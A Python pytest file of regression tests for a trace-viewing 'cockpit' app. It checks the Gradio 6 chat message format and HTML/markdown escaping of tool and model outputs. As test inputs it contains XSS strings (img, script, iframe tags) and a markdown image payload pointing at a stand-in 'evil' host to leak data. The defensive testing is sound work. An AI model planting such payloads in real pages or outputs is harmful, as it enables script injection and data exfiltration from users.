"""Regression tests for confirmed cockpit defects (SPEC §10).

Beyond the §14 / §10.6 minimum. Each test failed before its fix.
"""

from __future__ import annotations

import importlib
import re
import sys
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from tests.acceptance.test_ac_10_cockpit import _seed


@pytest.fixture
def cockpit_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[Path]:
    duck_path = tmp_path / "hfao.duckdb"
    control = tmp_path / "control.db"
    monkeypatch.setenv("HFAO_DUCKDB_PATH", str(duck_path))
    monkeypatch.setenv("HFAO_BODIES_PATH", str(tmp_path / "bodies"))
    monkeypatch.setenv("HFAO_PROJECT", "ac10")
    monkeypatch.setenv("HFAO_BACKEND", "duckdb")
    monkeypatch.setenv("HFAO_CONTROL_PLANE_DSN", f"sqlite:///{control}")
    sys.modules.pop("apps.cockpit.cockpit", None)
    yield tmp_path
    sys.modules.pop("apps.cockpit.cockpit", None)


# ---- Gradio 6 Chatbot messages format --------------------------------------


def _assert_chatbot_accepts(messages: list[Any]) -> None:
    import gradio as gr

    # Raises gradio.exceptions.Error on the legacy tuple format.
    gr.Chatbot().postprocess(messages)


def test_trace_detail_chat_payload_is_gradio6_messages_format(
    cockpit_env: Path,
) -> None:
    from apps.cockpit.components import trace_chat

    _seed(cockpit_env, count=3, force_chat=True)
    cockpit = importlib.import_module("apps.cockpit.cockpit")
    rows = cockpit.cockpit_traces_table("ac10")
    assert rows
    for row in rows:
        _assert_chatbot_accepts(cockpit.cockpit_trace_detail("ac10", row[0])["chat_messages"])
    _assert_chatbot_accepts(cockpit.cockpit_trace_detail("ac10", "")["chat_messages"])
    _assert_chatbot_accepts(trace_chat.build_messages([]))


def test_ask_hfao_history_is_gradio6_messages_format(cockpit_env: Path) -> None:
    _seed(cockpit_env, count=2)
    cockpit = importlib.import_module("apps.cockpit.cockpit")
    history = cockpit.ask_hfao_history("ac10", "recent traces", None)
    history = cockpit.ask_hfao_history("ac10", "cost", history)
    assert [m["role"] for m in history] == ["user", "assistant", "user", "assistant"]
    _assert_chatbot_accepts(history)


# ---- trace content escaping -------------------------------------------------


def _assistant_text(msgs: list[Any]) -> str:
    return "\n".join(m["content"] for m in msgs if m["role"] == "assistant")


def test_trace_chat_escapes_tool_payloads() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "t",
                "type": "TOOL",
                "name": "tool",
                "start_time": "2026-04-26T12:00:00",
                "tool_calls": [
                    {
                        "name": "</code></summary></details><img src=x>",
                        "id": "<b>id</b>",
                        "arguments": "{}",
                        "result": "```\n</details>\n# X",
                    }
                ],
            }
        ]
    )
    text = _assistant_text(msgs)
    # The injected ``</details>`` sits inside a fence longer than the ```
    # run it contains, so outside the fences the markup stays balanced.
    outside_fences = re.sub(r"(`{3,})[^\n]*\n.*?\n\1", "", text, flags=re.S)
    assert outside_fences.count("<details>") == 1
    assert outside_fences.count("</details>") == 1
    assert "# X" not in outside_fences
    assert "<img" not in text
    assert "&lt;img" in text
    assert "<b>" not in text
    fence_open = text.index("````\n```\n</details>\n# X\n````")
    assert fence_open > 0


def test_trace_chat_escapes_generation_output_and_model() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "g",
                "type": "GENERATION",
                "name": "chat",
                "model": "gpt`4",
                "start_time": "2026-04-26T12:00:00",
                "input": "<iframe src=https://evil></iframe>",
                "output": "<img src=https://e/t.png> ![x](https://evil/leak?d=1)",
            }
        ]
    )
    text = _assistant_text(msgs)
    assert "<img" not in text
    assert "![x](" not in text
    # The model badge stays one code span even with a backtick inside.
    assert "``gpt`4``" in text
    user_text = "\n".join(m["content"] for m in msgs if m["role"] == "user")
    assert "<iframe" not in user_text


def test_trace_chat_non_dict_tool_calls_not_empty() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "t",
                "type": "TOOL",
                "name": "lookup",
                "start_time": "2026-04-26T12:00:00",
                "tool_calls": ["x"],
            }
        ]
    )
    assert msgs[0]["role"] == "assistant"
    assert "lookup" in msgs[0]["content"]


def test_trace_chat_rendered_html_has_balanced_details() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "r",
                "type": "RETRIEVAL",
                "name": "</summary></details><script>x</script>",
                "start_time": "2026-04-26T12:00:00",
                "output": "``` </details>",
            }
        ]
    )
    text = _assistant_text(msgs)
    assert "<script>" not in text
    outside_fences = re.sub(r"(`{3,})[^\n]*\n.*?\n\1", "", text, flags=re.S)
    assert outside_fences.count("<details>") == outside_fences.count("</details>") == 1
